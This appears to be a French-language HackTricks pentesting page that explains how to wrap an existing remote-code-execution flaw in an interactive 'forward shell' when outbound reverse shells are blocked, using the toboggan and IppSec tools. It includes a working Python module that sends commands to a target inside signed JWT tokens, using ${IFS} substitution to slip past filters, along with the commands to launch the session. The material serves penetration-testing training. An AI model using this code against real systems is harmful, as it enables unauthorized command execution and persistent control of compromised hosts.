# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>Transférer un shell via un canal RCE existant

{{#include ../banners/hacktricks-training.md}}


Lorsqu’une RCE est disponible, mais qu’un shell inversé est bloqué par un pare-feu, un NAT ou un filtrage sortant, un shell direct via le canal RCE peut fournir une session semi-interactive.<sup>[[1]](#references)</sup>

Un outil recommandé à cette fin est [toboggan](https://github.com/n3rada/toboggan.git), qui enveloppe une primitive d’exécution de commandes dans une session interactive.<sup>[[1]](#references)</sup>

Pour utiliser toboggan, créez un module Python adapté au contexte RCE du système cible ; son interface de module attend une fonction `execute(command, timeout)` qui renvoie la sortie de la commande.<sup>[[1]](#references)</sup> Par exemple, un module nommé `nix.py` pourrait être structuré comme suit :

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Exécutez le module avec la syntaxe actuelle de la ligne de commande de toboggan :<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

Cela démarre la session interactive. Pour le backend Burp Suite intégré, utilisez `toboggan --request burp_request.xml` ; pour un backend enveloppant une commande, utilisez `toboggan --exec-wrapper '<command_template>'`.<sup>[[1]](#references)</sup>

Une autre possibilité est l’implémentation de shell direct `IppSec` [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[2]](#references)</sup>

Vous devez modifier les éléments suivants :<sup>[[2]](#references)</sup>

- L’URL de l’hôte vulnérable
- Le préfixe et le suffixe de votre charge utile (le cas échéant)
- La méthode d’envoi de la charge utile (en-têtes ? données ? informations supplémentaires ?)

Vous pouvez ensuite **envoyer des commandes** ou utiliser la **commande `upgrade`** pour obtenir un PTY complet ; l’implémentation interroge la sortie à intervalles d’environ 1,3 seconde.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [luge](https://github.com/n3rada/toboggan)
- [2] [shell inversé](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
